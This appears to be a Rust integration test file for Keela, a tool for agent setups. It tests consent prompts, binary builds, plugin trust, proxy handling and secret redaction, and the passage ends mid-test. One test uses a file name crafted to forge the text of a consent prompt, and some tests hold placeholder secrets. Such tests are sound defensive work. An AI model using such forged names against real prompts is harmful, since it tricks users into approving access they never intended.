    let source = r#"allow { run = ["sh"] }

fn main() -> Result {
  commands.run("sh", ["-c", "trap 'echo asked > end; exit' TERM; echo ready > begin; sleep 60 & wait"])?
}
"#;

    fs::write(folder.0.join("main.keela"), source).unwrap();

    let mut running = folder.command(&["run", "--allow"]).spawn().unwrap();
    let begin = std::time::Instant::now();

    while !folder.0.join("begin").exists() {
        assert!(begin.elapsed().as_secs() < 30, "the command did not begin");

        std::thread::sleep(std::time::Duration::from_millis(20));
    }

    assert!(Command::new("kill").arg(running.id().to_string()).status().unwrap().success());

    // Others see that it was ended, and not that it went wrong.
    let status = running.wait().unwrap();

    assert_eq!(std::os::unix::process::ExitStatusExt::signal(&status), Some(15));
    assert_eq!(folder.read("end"), "asked\n");
}

#[test]
fn somebody_who_agrees_to_a_command_knows_what_it_can_do() {
    let source = "allow { run = [\"git\"] }\n\nfn main() {}\n";
    let folder = Folder::new("asks-to-run", &[("main.keela", source)]);

    let (code, _, errors) = folder.run(&["run"]);

    assert_eq!(code, 3);
    assert!(errors.starts_with("main.keela wants to run `git`"), "{errors}");
}

#[test]
fn somebody_who_agrees_to_a_host_sees_how_it_is_reached() {
    let source = "allow {
  connect = [\"api.example.com\", \"http://localhost:3000\"]
  connect_unverified = [\"nas.local\"]
}

fn main() {}
";

    let folder = Folder::new("asks-to-connect", &[("main.keela", source)]);
    let (code, _, errors) = folder.run(&["run"]);

    assert_eq!(code, 3);

    assert!(
        errors.starts_with(
            "main.keela wants to connect to `api.example.com`, connect without encryption to `http://localhost:3000`, connect without checking who answers to `nas.local`. "
        ),
        "{errors}"
    );
}

const ASKS: &str = "allow {
  read = [\"notes\"]
  write = [\"notes\", \"..\"]
}

fn main() { print(\"it ran\") }
";

#[test]
fn a_program_does_not_run_before_somebody_agrees() {
    let folder = Folder::new("asks", &[("main.keela", ASKS)]);
    let (code, text, errors) = folder.run(&["run"]);

    assert_eq!((code, text.as_str()), (3, ""));

    let start = "main.keela wants to read `notes`, write and remove `notes`, write and remove `..`, which is `";

    assert!(errors.starts_with(start), "{errors}");
    assert!(errors.contains("run it with `--allow` if that is right."), "{errors}");

    assert_eq!(folder.run(&["run", "--allow"]), (0, "it ran\n".to_owned(), String::new()));

    // That was for one time.

    let (code, text, errors) = folder.run(&["run", "--json"]);

    assert_eq!((code, errors.as_str()), (3, ""));
    assert!(text.contains("\"complete\":false"), "{text}");
    assert!(text.contains("Nobody is here to agree"), "{text}");
}

#[cfg(unix)]
#[test]
fn a_name_cannot_change_what_is_asked() {
    let source = "allow { read = [\"notes\"] }\n\nfn main() {}\n";
    let folder = Folder::new("forges", &[("main.keela", source), ("q` and nothing, `z/a", "a")]);

    std::os::unix::fs::symlink("q` and nothing, `z", folder.0.join("notes")).unwrap();

    let (_, _, errors) = folder.run(&["run"]);

    assert!(errors.contains("/q\u{fffd} and nothing, \u{fffd}z`."), "{errors}");
}

/// Runs a command in a terminal of its own, types something, and returns what the terminal shows.
#[cfg(target_os = "linux")]
fn in_terminal(folder: &Folder, arguments: &[&str], typed: &str) -> String {
    command_in_terminal(folder.command(arguments), typed)
}

/// What somebody reads there. The colors have tests of their own.
#[cfg(target_os = "linux")]
fn command_in_terminal(command: Command, typed: &str) -> String {
    anstream::adapter::strip_str(&colored_in_terminal(command, typed)).to_string()
}

#[cfg(target_os = "linux")]
fn colored_in_terminal(mut command: Command, typed: &str) -> String {
    use std::io::Write;

    use rustix::pty::{OpenptFlags, grantpt, openpt, ptsname, unlockpt};

    let ours = openpt(OpenptFlags::RDWR | OpenptFlags::NOCTTY).unwrap();

    grantpt(&ours).unwrap();
    unlockpt(&ours).unwrap();

    let name = ptsname(&ours, Vec::new()).unwrap();
    let open = || fs::File::options().read(true).write(true).open(name.to_str().unwrap()).unwrap();

    command.stdin(open()).stdout(open()).stderr(open());

    let mut ours = fs::File::from(ours);

    // First, because the terminal shows what is typed, and that could land in the middle of a line.
    ours.write_all(typed.as_bytes()).unwrap();

    let mut running = command.spawn().unwrap();

    // The end shows only when nobody else holds the terminal.
    drop(command);

    let mut shown = Vec::new();

    // Linux says so with an error, after everything was read.
    let _ = ours.read_to_end(&mut shown);

    running.wait().unwrap();

    String::from_utf8(shown).unwrap().replace('\r', "")
}

#[cfg(target_os = "linux")]
#[test]
fn an_answer_counts_until_something_changes() {
    let folder = Folder::new("agrees", &[("main.keela", ASKS)]);
    let run = |typed| in_terminal(&folder, &["run"], typed);

    let refused = run("\n");

    assert!(refused.contains("├─ Read `notes`\n├─ Write and remove `notes`\n"), "{refused}");
    assert!(refused.contains("\n\nAllow this? [y/N]\n› "), "{refused}");
    assert!(refused.contains("did not run, because you did not agree"), "{refused}");
    assert!(!refused.contains("it ran"), "{refused}");

    // The end of the input is a no as well.
    let ended = run("\x04");

    assert!(ended.contains("[y/N]\n› \n"), "{ended:?}");

    let agreed = run("y\n");

    assert!(agreed.contains("Allow this?") && agreed.contains("it ran"), "{agreed}");

    // Nobody has to be there any more.

    assert_eq!(folder.run(&["run"]), (0, "it ran\n".to_owned(), String::new()));

    // The same words mean another place now.
    fs::create_dir(folder.0.join("elsewhere")).unwrap();
    std::os::unix::fs::symlink("elsewhere", folder.0.join("notes")).unwrap();

    assert!(folder.run(&["run"]).2.contains("/elsewhere`"));

    // Neither do two names that look the same when they are shown.
    fs::remove_file(folder.0.join("notes")).unwrap();

    for name in [b"\xff", b"\xfe"] {
        let target: &std::ffi::OsStr = std::os::unix::ffi::OsStrExt::from_bytes(name);

        fs::create_dir(folder.0.join(target)).unwrap();
        std::os::unix::fs::symlink(target, folder.0.join("notes")).unwrap();

        assert!(run("y\n").contains("Allow this?"));

        fs::remove_file(folder.0.join("notes")).unwrap();
    }

    fs::write(folder.0.join("main.keela"), ASKS.replace("[\"notes\"]", "[\"plans\"]")).unwrap();

    assert_eq!(folder.run(&["run"]).0, 3);
}

#[cfg(target_os = "linux")]
#[test]
fn a_command_comes_with_a_warning() {
    let source = "allow { run = [\"sh\"] }\n\nfn main() { print(\"it ran\") }\n";
    let folder = Folder::new("warns", &[("main.keela", source)]);
    let shown = in_terminal(&folder, &["run"], "y\n");

    assert!(shown.contains("A command can do everything that you can"), "{shown}");
    assert!(shown.contains("it ran"), "{shown}");
}

#[test]
fn a_proxy_that_cannot_be_used_is_not_left_out() {
    let source = "allow {
  connect = [\"http://localhost:1\"]
  connect_unverified = [\"localhost:1\"]
}

fn main() {
  print(http.get(\"http://localhost:1/\") else error { error.message })
  print(http.get(\"https://localhost:1/\") else error { error.message })
}
";

    let folder = Folder::new("proxy", &[("main.keela", source)]);

    let run = |name: &str, value: &str, except: &str| {
        let mut command = Command::new(env!("CARGO_BIN_EXE_keela"));

        for name in ["ALL_PROXY", "HTTPS_PROXY", "HTTP_PROXY", "NO_PROXY"] {
            command.env_remove(name).env_remove(name.to_lowercase());
        }

        let ran = command
            .args(["run", "--allow"])
            .env(name, value)
            .env("NO_PROXY", "")
            .env("no_proxy", except)
            .current_dir(&folder.0)
            .output()
            .unwrap();

        String::from_utf8(ran.stdout).unwrap()
    };

    let socks = run("ALL_PROXY", "socks5://me:secret@localhost:1", "");

    assert!(socks.contains("`ALL_PROXY` in the environment is a kind of proxy"), "{socks}");
    assert!(!socks.contains("secret"), "{socks}");

    let wrong = run("https_proxy", "htp://me:secret@localhost:1", "");

    assert!(wrong.contains("in the environment is no address of a proxy"), "{wrong}");
    assert!(!wrong.contains("secret"), "{wrong}");

    // Without the check of the host, nobody would check the proxy either.
    let encrypted = run("HTTPS_PROXY", "https://me:secret@localhost:1", "");

    assert!(encrypted.contains("does not work through the encrypted proxy"), "{encrypted}");
    assert!(encrypted.contains("the proxy in `HTTPS_PROXY` does not answer"), "{encrypted}");

    // Nobody looks at a proxy that is not used.
    for value in ["socks5://localhost:1", "htp://localhost:1"] {
        let direct = run("ALL_PROXY", value, "none.example, localhost");

        assert_eq!(direct.matches("nobody answers there").count(), 2, "{direct}");
    }
}

#[test]
fn a_closed_output_ends_quietly() {
    let (reader, writer) = std::io::pipe().unwrap();

    drop(reader);

    let output = Command::new(env!("CARGO_BIN_EXE_keela"))
        .arg("version")
        .stdout(writer)
        .stderr(Stdio::piped())
        .output()
        .unwrap();

    assert!(output.status.success());
    assert!(output.stderr.is_empty());
}

// Only Linux has a device that refuses every write.
#[cfg(target_os = "linux")]
#[test]
fn a_failed_write_is_reported_on_standard_error() {
    let full = std::fs::OpenOptions::new().write(true).open("/dev/full").unwrap();

    let output = Command::new(env!("CARGO_BIN_EXE_keela"))
        .arg("version")
        .stdout(full)
        .stderr(Stdio::piped())
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));
    assert!(String::from_utf8(output.stderr).unwrap().starts_with("keela: "));
}

/// Keela in a folder of its own, beside runtimes that only say what they are for.
fn installed(folder: &Folder, runtimes: &[(&str, &str)]) -> PathBuf {
    let suffix = std::env::consts::EXE_SUFFIX;
    let keela = folder.0.join(format!("keela{suffix}"));

    // A second name is enough, and a copy would take long.
    if fs::hard_link(env!("CARGO_BIN_EXE_keela"), &keela).is_err() {
        fs::copy(env!("CARGO_BIN_EXE_keela"), &keela).unwrap();
    }

    for (name, text) in runtimes {
        fs::write(folder.0.join(name), [text.as_bytes(), &[0; 64]].concat()).unwrap();
    }

    keela
}

fn build(folder: &Folder, keela: &Path, arguments: &[&str]) -> (i32, String, String) {
    let output = Command::new(keela).arg("build").args(arguments).current_dir(&folder.0).output();
    let output = output.unwrap();
    let text = |bytes| String::from_utf8(bytes).unwrap().replace('\\', "/");

    (output.status.code().unwrap(), text(output.stdout), text(output.stderr))
}

fn here() -> String {
    format!("{}-{}", std::env::consts::OS, std::env::consts::ARCH)
}

const VERSION: &str = env!("CARGO_PKG_VERSION");

#[test]
fn build_puts_a_program_and_its_runtime_into_one_file() {
    let main = "allow {\n  read = [\"notes\"]\n  run = [\"git\"]\n}\n\nfn main() {}\n";
    let folder = Folder::new("build", &[("tasks/clean.keela", main)]);
    let suffix = std::env::consts::EXE_SUFFIX;
    let runtime = format!("keela-runtime {VERSION} {}\n", here());
    let keela = installed(&folder, &[(&format!("keela-runtime{suffix}"), &runtime)]);

    let (code, result, beside) = build(&folder, &keela, &["tasks/clean.keela"]);
    let (first, rest) = result.split_once('\n').unwrap();

    assert_eq!((code, beside.as_str()), (0, ""));
    assert!(first.starts_with(&format!("Built clean{suffix} for {}, 0.", here())), "{first}");

    assert_eq!(
        rest,
        "
▌ What It May Do Without Asking
├─ Read `notes`
└─ Run `git`

A command can do everything that you can, also what is not in this list.\n"
    );

    let made = folder.0.join(format!("clean{suffix}"));
    let bytes = fs::read(&made).unwrap();

    assert!(bytes.starts_with(runtime.as_bytes()));

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;

        assert_eq!(made.metadata().unwrap().permissions().mode() & 0o100, 0o100);
    }

    // The next one takes its place, and says the same to a tool.
    let (code, result, _) = build(&folder, &keela, &["tasks/clean.keela", "--json"]);

    let built = format!(
        r#""built":{{"file":"clean{suffix}","system":"{}","bytes":{},"allows":["read `notes`","run `git`"]}}}}"#,
        here(),
        bytes.len()
    );

    assert_eq!(code, 0);
    assert!(result.trim_end().ends_with(&built), "{result}");
    assert_eq!(fs::read(&made).unwrap(), bytes, "the same program gives the same file");
    assert_eq!(files_in(&folder.0).len(), 4, "nothing is left behind");
}

#[test]
fn build_does_not_replace_what_keela_did_not_build() {
    let folder = Folder::new("build-over", &[("main.keela", "fn main() {}\n"), ("mine", "text")]);
    let runtime = format!("keela-runtime {VERSION} {}\n", here());
    let name = format!("keela-runtime{}", std::env::consts::EXE_SUFFIX);
    let keela = installed(&folder, &[(&name, &runtime)]);

    fs::create_dir(folder.0.join("folder")).unwrap();

    for output in ["mine", "folder", "main.keela"] {
        let (code, result, beside) = build(&folder, &keela, &["--output", output]);

        assert_eq!((code, result.as_str()), (3, ""));

        assert_eq!(
            beside,
            format!(
                "{output} is there already, and Keela did not build it. Choose another name with `--output`. [K005]\n"
            )
        );
    }

    assert_eq!(folder.read("mine"), "text");
    assert_eq!(folder.read("main.keela"), "fn main() {}\n");

    let (code, _, beside) = build(&folder, &keela, &["--output", "nowhere/main"]);

    assert_eq!(code, 3);
    assert!(beside.starts_with("Cannot write nowhere/main: "), "{beside}");
}

#[test]
fn build_takes_only_the_right_runtime() {
    let folder = Folder::new("build-runtime", &[("main.keela", "fn main() {}\n")]);

    let keela = installed(
        &folder,
        &[
            ("keela-runtime-linux-x86_64", &format!("keela-runtime {VERSION} linux-aarch64\n")),
            ("keela-runtime-linux-aarch64", "keela-runtime 0.0.1 linux-aarch64\n"),
            ("keela-runtime-macos-x86_64", "something else"),
            (
                "keela-runtime-windows-x86_64.exe",
                &format!("keela-runtime {VERSION} windows-x86_64\n"),
            ),
        ],
    );

    let system = |name: &str| build(&folder, &keela, &["--system", name]);

    // The runtime of this system has no name of a system.
    for (name, expected) in [
        (
            "linux-x86_64",
            format!(
                "is the runtime of Keela {VERSION} for linux-aarch64, and not of Keela {VERSION} for linux-x86_64. Take it from Keela {VERSION} on that system.\n"
            ),
        ),
        (
            "linux-aarch64",
            format!(
                "is the runtime of Keela 0.0.1 for linux-aarch64, and not of Keela {VERSION} for linux-aarch64. Take it from Keela {VERSION} on that system.\n"
            ),
        ),
        (
            "macos-x86_64",
            format!("is no runtime of Keela. Take it from Keela {VERSION} on that system.\n"),
        ),
        ("macos-aarch64", format!("is not there. Take it from Keela {VERSION} on that system.\n")),
    ] {
        let (code, result, beside) = system(name);

        if name == here() {
            assert!(beside.ends_with("is not there. Install Keela again.\n"), "{beside}");
        } else {
            assert!(beside.ends_with(&expected), "{beside}");
        }

        assert_eq!((code, result.as_str()), (3, ""), "{name}");
    }

    if here() != "windows-x86_64" {
        let (code, result, beside) = system("windows-x86_64");

        assert_eq!((code, beside.as_str()), (0, ""));
        assert!(result.starts_with("Built main.exe for windows-x86_64, "), "{result}");
    }

    assert_eq!(system("amiga").0, 2);
}

#[test]
fn build_shows_the_mistakes_of_a_program() {
    let folder = Folder::new("build-mistake", &[("main.keela", "fn main() {\n  print(a)\n}\n")]);
    let (code, result, _) = folder.run(&["build"]);

    assert_eq!(code, 1);
    assert!(result.contains("main.keela:2:9: there is no `a` here"), "{result}");
}

#[test]
fn explain_says_what_a_field_takes() {
    let folder = Folder::new("explain", &[]);

    let (code, result, _) = folder.run(&["explain"]);

    assert_eq!(code, 0);
    assert!(result.contains("├─ agent\n│  └─ Does one kind of work"), "{result}");

    let (_, result, _) = folder.run(&["explain", "skill"]);

    assert!(
        result.starts_with("▌ skill\nSomething to look up when a task needs it\n\n"),
        "{result}"
    );

    assert!(result.contains("Takes `String`, required\n"), "{result}");

    let (_, result, _) = folder.run(&["explain", "agent.tools"]);

    assert!(result.contains("└─ web_search\n   └─ Searches the web\n"), "{result}");

    let (_, result, _) = folder.run(&["explain", "agent.allow", "--json"]);

    assert!(
        result.contains(
            r#""inside":[{"name":"read","takes":"List<String>","needed":false,"note":"Files"#
        ),
        "{result}"
    );

    let (_, result, _) = folder.run(&["explain", "hook.timeout", "--json"]);

    assert!(
        result.contains(r#""explained":{"name":"hook.timeout","takes":"Duration","needed":false"#),
        "{result}"
    );

    let (code, _, said) = folder.run(&["explain", "tool"]);

    assert_eq!(code, 2);
    assert!(said.contains("agent.tools"), "{said}");
}

#[test]
fn check_finds_what_would_not_work_in_a_setup() {
    let folder = Folder::new(
        "setup",
        &[
            ("main.keela", "pub mcp tickets {}\n"),
            ("fine.keela", "pub agent a { model = \"b\" }\n"),
        ],
    );

    let (code, result, _) = folder.run(&["check"]);

    assert_eq!(code, 1);
    assert!(result.contains("nothing says where the server `tickets` is"), "{result}");
    assert_eq!(folder.run(&["check", "fine.keela"]).0, 0);
}

#[test]
fn what_could_be_a_secret_is_never_shown() {
    let folder = Folder::new(
        "pasted",
        &[
            (
                "main.keela",
                "const a = secret(\"sk-live-abc\")\nconst b = secret(\"sk-live-{c}\")\n",
            ),
            ("type.keela", "const a: Strin = secret(\"sk-live-abc\")\n"),
            ("lines.keela", "const a = secret(\n  \"sk-live-abc\", b\n)\n"),
            ("open.keela", "const a = secret(\"sk-live-abc\n"),
        ],
    );

    for file in ["main.keela", "type.keela", "lines.keela", "open.keela"] {
        let (code, result, said) = folder.run(&["check", file]);

        assert_eq!(code, 1);
        assert!(result.contains("K") && !result.contains("sk-live"), "{result}");
        assert!(!said.contains("sk-live"), "{said}");
    }
}

#[test]
fn the_name_of_a_secret_is_shown_like_everything_else() {
    let folder =
        Folder::new("named", &[("main.keela", "const a: String = secret(\"API_TOKEN\")\n")]);

    assert!(folder.run(&["check"]).1.contains("secret(\"API_TOKEN\")\n"));
}

/// A script that gives the same answer to every question.
#[cfg(unix)]
#[test]
fn target_test_says_what_a_plugin_is_missing() {
    use std::os::unix::fs::PermissionsExt;

    let folder = Folder::new(
        "plugin",
        &[(
            "plugin.sh",
            "#!/bin/sh\ncat > /dev/null\necho '{\"protocol\":2,\"answer\":{\"speaks\":[7]}}'\n",
        )],
    );

    let plugin = folder.0.join("plugin.sh");

    fs::set_permissions(&plugin, fs::Permissions::from_mode(0o755)).unwrap();

    let (code, result, _) = folder.run(&["target", "test", "./plugin.sh"]);

    assert_eq!(code, 1);
    assert!(result.contains("✗ It refuses a version of the protocol"), "{result}");

    assert!(
        result.contains(
            "─ It speaks version 7, and this Keela speaks version 3 of the protocol. Update Keela\n"
        ),
        "{result}"
    );

    assert!(result.ends_with("3 requirements not met.\n"), "{result}");

    // A script is found although it runs in another folder, and everything after the program is for it.
    let (_, with_a_shell, _) = folder.run(&["target", "test", "sh", "plugin.sh", "--json"]);

    assert_eq!(with_a_shell, result);

    let (_, result, _) = folder.run(&["--json", "target", "test", "./plugin.sh"]);

    assert!(result.contains(r#""met":false,"failure":"it speaks"#), "{result}");

    // Whole setups come from a folder, which has to have some.
    let (code, result, errors) =
        folder.run(&["target", "test", "--fixtures", "setups", "./plugin.sh"]);

    assert_eq!((code, result.as_str()), (3, ""));
    assert!(errors.starts_with("Cannot open the fixtures in setups: "), "{errors}");
    assert_eq!(folder.run(&["target", "test", "--record", "./plugin.sh"]).0, 2);
}

#[test]
fn target_test_tries_whole_setups() {
    let Some(paper) = paper() else { return };

    let folder = Folder::new(
        "tries-setups",
        &[("setups/team/project/.paper/writer.md", "Writes.\n\nBe kind.\n")],
    );

    let paper = paper.to_str().unwrap();
    let test = ["target", "test", "--fixtures", "setups", "--record", paper];
    let (_, result, errors) = folder.run(&test);

    assert_eq!(errors, "");
    assert!(result.contains("✓ It exports every fixture\n"), "{result}");
    assert!(result.contains("✓ It writes every fixture so that an export says"), "{result}");
    assert!(folder.read("setups/team/export.json").contains("Be kind."));
    assert!(folder.read("setups/team/write.json").contains(".paper/writer.md"));
}

/// A plugin for a target that knows only the instructions and the hooks of an agent.
#[cfg(unix)]
const DESK: &str = r#"#!/bin/sh
cat > /dev/null
echo '{"protocol":3,"answer":{"description":{"name":"desk","title":"Desk","version":"1.2",
"features":[{"of":"agent","field":"instructions"}],"options":[],
"places":[{"scope":"home","path":".desk/"}]}}}'
"#;

/// A plugin that has something only for a home, and refuses what a setup says about it.
#[cfg(unix)]
const PICKY: &str = r#"#!/bin/sh
read -r question
case "$question" in
  *'"describe"'*) echo '{"protocol":3,"answer":{"description":{"name":"desk","title":"Desk","version":"1",
"features":[{"of":"agent","field":"instructions"},{"of":"agent","field":"skills"},{"of":"skill","field":"description"},
{"of":"skill","field":"instructions"},{"of":"agent","field":"model","scope":"home"}],
"places":[{"scope":"project","path":".desk/"},{"scope":"home","path":".desk/"}]}}}' | tr -d '\n' ;;
  *) echo '{"protocol":3,"answer":{"refused":[{"kind":"skill","name":"tidy","field":"instructions","why":"it is too long. Make it shorter"},
{"kind":"agent","name":"reviewer","why":"it has no name that Desk takes"}]}}' | tr -d '\n' ;;
esac
"#;

#[cfg(unix)]
#[test]
fn what_a_plugin_refuses_shows_where_it_stands() {
    let main = r#"skill tidy {
    description = "Cleans up."
    instructions = "Clean up."
}

pub agent reviewer {
    targets = [desk]
    instructions = "Look for bugs."
    skills = [tidy]
}

pub agent guest {
    targets = [desk]
    model = "large"
    instructions = "Say hello."
}
"#;

    let folder = Folder::new("picky", &[("main.keela", main), ("desk.sh", PICKY)]);

    assert_eq!(folder.run(&["target", "add", "desk.sh", "--allow"]).0, 0);

    // What only a home has is found before anybody asks the plugin.
    for command in ["build", "plan"] {
        let (code, result, errors) = folder.run(&[command]);

        assert_eq!((code, errors.as_str()), (1, ""), "{command}");
        assert!(result.contains("Desk has no `model` for a project"), "{command}: {result}");
        assert!(result.contains("main.keela:14:5"), "{command}: {result}");
        assert!(!result.contains("too long"), "{command}: {result}");
    }

    let (code, result, errors) = folder.run(&["build", "--home"]);

    assert_eq!((code, errors.as_str()), (1, ""));

    let [skill, agent] = [
        ("too long. Make it shorter", "main.keela:3:5"),
        ("no name that Desk takes", "main.keela:6:"),
    ]
    .map(|(why, place)| {
        assert!(result.contains(place), "{result}");
        result.find(why).unwrap_or_else(|| panic!("{result}"))
    });

    assert!(skill < agent, "{result}");
    assert!(!folder.0.join("build").exists());

    let (_, result, _) = folder.run(&["build", "--home", "--json"]);

    assert!(
        result.contains(r#""message":"Desk cannot have this: it is too long. Make it shorter""#),
        "{result}"
    );
}

#[cfg(unix)]
#[test]
fn a_setup_is_checked_for_the_targets_that_are_installed() {
    let main = r#"pub agent reviewer {
    targets = [desk]
    instructions = "Look for bugs."
}

pub agent guest {
    instructions = "Say hello."
    description = "Is kind"
    model = "large"
}
"#;

    let folder = Folder::new("installed", &[("main.keela", main), ("desk.sh", DESK)]);
    let (code, result, _) = folder.run(&["check"]);

    assert_eq!(code, 1);
    assert!(result.contains("there is no target `desk`"), "{result}");

    assert!(
        result.contains("If it comes with Keela, `keela target add desk` installs it"),
        "{result}"
    );

    // Nobody can agree here, so nothing of it runs.
    let (code, _, said) = folder.run(&["target", "add", "desk.sh"]);

    assert_eq!(code, 3);
    assert!(said.contains("so add `--allow` if you trust it"), "{said}");

    let wrong = "0".repeat(64);
    let (code, _, said) = folder.run(&["target", "add", "desk.sh", "--allow", "--sha256", &wrong]);

    assert_eq!(code, 3);
    assert!(said.contains("is another file than the one you want"), "{said}");

    let (code, result, _) = folder.run(&["target", "add", "desk.sh", "--allow"]);

    assert_eq!(code, 0);

    assert!(
        result.starts_with("▌ Target Plugins\n└─ desk\n   ├─ Desk 1.2\n   ├─ From "),
        "{result}"
    );

    assert!(result.ends_with("A setup names it as in `targets = [desk]`.\n"), "{result}");

    // The file that it came from is not needed any more.
    fs::remove_file(folder.0.join("desk.sh")).unwrap();

    assert_eq!(folder.run(&["check"]).0, 0);
    assert_eq!(folder.run(&["run"]).1, folder.run(&["run"]).1);

    // The guest is for nobody yet, so only now it shows what the desk has nothing for.
    let (code, result, _) = folder.run(&["check", "--target", "desk"]);

    assert_eq!(code, 0, "{result}");

    for field in ["model", "description"] {
        let line = format!("─ `{field}` of the agent `guest` at main.keela:");

        assert!(result.contains(&line), "{result}");
    }

    let (_, result, _) = folder.run(&["check", "--target", "desk", "--json"]);

    assert!(
        result.contains(r#""omitted":[{"target":"desk","what":"`description` of the agent"#),
        "{result}"
    );

    let (code, _, said) = folder.run(&["check", "--target", "phone"]);

    assert_eq!(code, 3);
    assert!(said.contains("No plugin for the target `phone` is installed"), "{said}");

    let (_, result, _) = folder.run(&["target", "list", "--json"]);

    assert!(
        result.contains(r#""targets":[{"name":"desk","title":"Desk","version":"1.2""#),
        "{result}"
    );

    assert_eq!(folder.run(&["target", "remove", "desk"]).1, "Desk is removed.\n");
    assert_eq!(folder.run(&["target", "remove", "desk"]).0, 3);

    let (code, result, _) = folder.run(&["target", "list"]);

    assert_eq!(code, 0);
    assert!(result.starts_with("No plugin is installed."), "{result}");
}

/// The plugins of a release are in a folder beside Keela, and only their names say what they are for.
#[cfg(unix)]
#[test]
fn a_plugin_that_comes_with_keela_is_installed_by_name() {
    let phone =
        &DESK.replace(r#""name":"desk","title":"Desk""#, r#""name":"cell_phone","title":"Phone""#);

    let setup = "pub agent a { targets = [desk], instructions = \"b\" }\n";

    let folder = Folder::new(
        "shipped",
        &[
            ("bin/keela-plugins/keela-plugin-desk", DESK),
            ("bin/keela-plugins/keela-plugin-cell-phone", phone),
            ("bin/keela-plugins/README.md", "Not a plugin."),
            ("main.keela", setup),
        ],
    );

    fs::copy(env!("CARGO_BIN_EXE_keela"), folder.0.join("bin/keela")).unwrap();

    // Most people call Keela through a link.
    std::os::unix::fs::symlink("bin/keela", folder.0.join("link")).unwrap();

    let run = |arguments: &[&str]| {
        let mut command = Command::new(folder.0.join("link"));
        let same = folder.command(arguments);

        command.args(arguments).current_dir(&folder.0);

        for (name, value) in same.get_envs() {
            match value {
                Some(value) => command.env(name, value),
                None => command.env_remove(name),
            };
        }

        let output = command.output().unwrap();
        let text = |bytes| String::from_utf8(bytes).unwrap();

        (output.status.code().unwrap(), text(output.stdout), text(output.stderr))
    };

    let (code, result, _) = run(&["target", "list"]);

    assert_eq!(code, 0);

    assert_eq!(
        result,
        "No plugin is installed.\nKeela comes with plugins for cell_phone, desk. Install one with \
         `keela target add cell_phone`.\n"
    );

    // What names a target without a plugin says what to do about it.
    let (_, _, said) = run(&["check", "--target", "desk"]);

    assert!(said.contains("Install one with `keela target add desk`."), "{said}");

    let (_, _, said) = run(&["check", "--target", "tablet"]);

    assert!(said.contains("Install one with `keela target add PROGRAM`."), "{said}");

    let (code, _, said) = run(&["target", "add", "tablet", "--allow"]);

    assert_eq!(code, 3);

    assert!(
        said.contains("No plugin for `tablet` comes with Keela. It has `cell_phone`, `desk`"),
        "{said}"
    );

    // A setup of a stranger can bring a program of that name, and nobody should take it for one of Keela.
    fs::write(folder.0.join("tablet"), DESK).unwrap();

    let (code, _, said) = run(&["target", "add", "tablet", "--allow"]);

    assert_eq!(code, 3);
    assert!(said.contains("For a plugin in a file, give its path, such as `./tablet`"), "{said}");

    // Its name is no reason to trust it, and the question shows the whole path.
    let (code, _, said) = run(&["target", "add", "desk"]);

    assert_eq!(code, 3);

    assert!(
        said.contains("/bin/keela-plugins/keela-plugin-desk would run with your rights"),
        "{said}"
    );

    let (code, result, said) = run(&["target", "add", "desk", "--allow"]);

    assert_eq!(code, 0, "{said}");
    assert!(result.contains("─ desk\n   ├─ Desk 1.2\n"), "{result}");
    assert_eq!(run(&["target", "add", "keela-plugin-cell-phone", "--allow"]).0, 0);
    assert_eq!(run(&["check"]).0, 0);

    let (_, result, _) = run(&["target", "list", "--json"]);

    assert!(result.contains(r#""available":[],"updates":[]"#), "{result}");

    // An update of Keela brings new files, and what somebody trusted stays until they take the new one.
    let newer = DESK.replace(r#""version":"1.2""#, r#""version":"1.3""#);

    fs::write(folder.0.join("bin/keela-plugins/keela-plugin-desk"), newer).unwrap();

    let (_, result, _) = run(&["target", "list"]);

    assert!(result.contains("Desk 1.2"), "{result}");

    assert!(
        result.ends_with(
            "Keela now comes with another version for desk. Take it with `keela target add desk`.\n"
        ),
        "{result}"
    );

    let (_, result, _) = run(&["target", "add", "desk", "--allow"]);

    assert!(result.contains("instead of Desk 1.2"), "{result}");
    assert!(!run(&["target", "list"]).1.contains("another version"));

    // A Keela that is somewhere else by now still knows which ones came with it.
    let moved = folder.0.join("bin/keela-plugins/keela-plugin-desk");

    fs::write(&moved, DESK).unwrap();
    fs::rename(folder.0.join("bin"), folder.0.join("programs")).unwrap();
    fs::remove_file(folder.0.join("link")).unwrap();
    std::os::unix::fs::symlink("programs/keela", folder.0.join("link")).unwrap();

    let (_, result, _) = run(&["target", "list"]);

    assert!(result.contains("another version for desk."), "{result}");

    // One from elsewhere is a choice, and Keela offers nothing in its place.
    let own = DESK.replace(r#""version":"1.2""#, r#""version":"9""#);

    fs::write(folder.0.join("own.sh"), own).unwrap();

    assert_eq!(run(&["target", "add", "own.sh", "--allow"]).0, 0);
    assert!(!run(&["target", "list"]).1.contains("another version"));
}

#[cfg(unix)]
const OPTION: &str =
    r#""options":[{"of":"agent","name":"color","takes":"text","note":"Its color"}]"#;

#[cfg(unix)]
#[test]
fn a_damaged_plugin_stops_only_who_needs_it() {
    let main = "fn main() { print(\"hi\") }\n";
    let setup = "pub agent a { targets = [desk], instructions = \"b\" }\n";
    let desk = &DESK.replace(r#""options":[]"#, OPTION);
    let own = "pub agent a { desk { color = \"b\" } }\n";

    let files =
        [("main.keela", main), ("setup.keela", setup), ("own.keela", own), ("desk.sh", desk)];

    let folder = Folder::new("damaged-plugin", &files);

    assert_eq!(folder.run(&["target", "add", "desk.sh", "--allow"]).0, 0);

    let listed = folder.run(&["target", "list"]);
    let record = find(&folder.0, "desk.json").unwrap();

    fs::write(&record, "{").unwrap();

    assert_eq!(folder.run(&["run"]), (0, "hi\n".to_owned(), String::new()));
    assert_eq!(folder.run(&["check"]).0, 0);

    // One of them has a field that only this plugin knows, and never names it in `targets`.
    for arguments in
        [&["check", "setup.keela"][..], &["check", "own.keela"], &["check", "--target", "desk"]]
    {
        let (code, _, said) = folder.run(arguments);

        assert_eq!(code, 3);
        assert!(said.contains("is damaged. Run `keela target remove desk`"), "{said}");
    }

    assert_eq!(folder.run(&["target", "add", "desk.sh", "--allow"]).0, 0);

    assert_eq!(folder.run(&["target", "list"]), listed);
    assert_eq!(folder.run(&["check", "own.keela"]).0, 0);
}

/// A file somewhere in a folder, because each system has another place for data.
#[cfg(unix)]
fn find(folder: &Path, name: &str) -> Option<PathBuf> {
    fs::read_dir(folder).unwrap().flatten().find_map(|entry| match entry.path() {
        path if path.is_dir() => find(&path, name),
        path => (entry.file_name() == name).then_some(path),
    })
}

#[cfg(target_os = "linux")]
#[test]
fn a_plugin_is_installed_and_replaced_only_after_a_yes() {
